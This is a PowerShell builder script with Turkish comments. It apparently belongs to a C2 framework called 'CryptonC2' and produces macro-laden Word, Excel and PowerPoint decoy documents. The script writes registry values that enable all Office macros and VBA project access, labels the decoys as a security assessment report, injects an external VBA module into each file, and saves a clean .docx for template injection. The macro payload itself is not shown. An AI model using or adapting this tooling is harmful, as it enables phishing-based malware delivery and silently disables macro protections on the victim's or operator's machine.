# CryptonC2 template builder - Word/Excel/PowerPoint COM ile makro dokuman uretir
$ErrorActionPreference = "Stop"
$repo = Split-Path -Parent $MyInvocation.MyCommand.Path
$templates = Join-Path $repo "templates"
New-Item -ItemType Directory -Force $templates | Out-Null
$vba = Get-Content (Join-Path $repo "macro_vba.bas") -Raw
# "Attribute VB_Name" satiri modul govdesinde gecersizdir (derleme hatasi
# verir) - COM ile kod eklemeden once cikar
$vba = ($vba -split "`r`n|`n" |
        Where-Object { $_ -notmatch '^\s*Attribute\s' }) -join "`r`n"

# Office VBA projesine erisim guveni + tum makrolari etkinlestir (kurulum icin)
$keys = @("HKCU:\Software\Microsoft\Office\16.0\Word\Security",
          "HKCU:\Software\Microsoft\Office\16.0\Excel\Security",
          "HKCU:\Software\Microsoft\Office\16.0\PowerPoint\Security")
foreach ($k in $keys) {
    if (-not (Test-Path $k)) { New-Item -Path $k -Force | Out-Null }
    Set-ItemProperty -Path $k -Name AccessVBOM -Value 1 -Type DWord
    Set-ItemProperty -Path $k -Name VBAWarnings -Value 1 -Type DWord
}

# ---------------- WORD (.docm) ----------------
$word = New-Object -ComObject Word.Application
$word.Visible = $false
$doc = $word.Documents.Add()
$doc.Content.Text = "Crypton Guvenlik Degerlendirme Raporu`r`nBu dokuman ic test amacli hazirlanmistir."
# 1) Makrosuz temiz .docx (sablon enjeksiyonu icin)
$doc.SaveAs2([string](Join-Path $templates "template.docx"), 16)  # wdFormatXMLDocument
# 2) Makrolu .docm (klasik yontem)
$doc.SaveAs2([string](Join-Path $templates "template.docm"), 13)  # wdFormatXMLDocumentMacroEnabled
$mod = $doc.VBProject.VBComponents.Add(1)
$mod.Name = "CryptonMod"
$mod.CodeModule.AddFromString($vba)
$doc.SaveAs2([string](Join-Path $templates "template.docm"), 13)  # wdFormatXMLDocumentMacroEnabled
$doc.Close($false)
$word.Quit()
Write-Host "[OK] template.docm"

# ---------------- EXCEL (.xlsm) ----------------
$excel = New-Object -ComObject Excel.Application
$excel.Visible = $false
$excel.DisplayAlerts = $false
$wb = $excel.Workbooks.Add()
$wb.Worksheets.Item(1).Range("A1").Value2 = "Crypton Guvenlik Degerlendirme - Test Tablosu"
$mod = $wb.VBProject.VBComponents.Add(1)
$mod.Name = "CryptonMod"
$mod.CodeModule.AddFromString($vba)
$wb.SaveAs([string](Join-Path $templates "template.xlsm"), 52)  # xlOpenXMLWorkbookMacroEnabled
$wb.Close($false)
$excel.Quit()
Write-Host "[OK] template.xlsm"

# ---------------- POWERPOINT (.pptm) ----------------
$ppt = New-Object -ComObject PowerPoint.Application
$pres = $ppt.Presentations.Add($false)   # msoFalse: gorunmez
$slide = $pres.Slides.Add(1, 12)         # ppLayoutBlank=12
$tb = $slide.Shapes.AddTextbox(1, 40, 40, 600, 80)
$tb.TextFrame.TextRange.Text = "Crypton Guvenlik Sunumu - Test"
$mod = $pres.VBProject.VBComponents.Add(1)
$mod.Name = "CryptonMod"
$mod.CodeModule.AddFromString($vba)
$pres.SaveAs([string](Join-Path $templates "template.pptm"), 25)  # ppSaveAsOpenXMLPresentationMacroEnabled
$pres.Close()
$ppt.Quit()
Write-Host "[OK] template.pptm"

# COM sureclerini temizle
Get-Process WINWORD, EXCEL, POWERPNT -ErrorAction SilentlyContinue |
    Where-Object { $_.MainWindowTitle -eq "" } | Stop-Process -Force -ErrorAction SilentlyContinue
Write-Host "Tamamlandi."
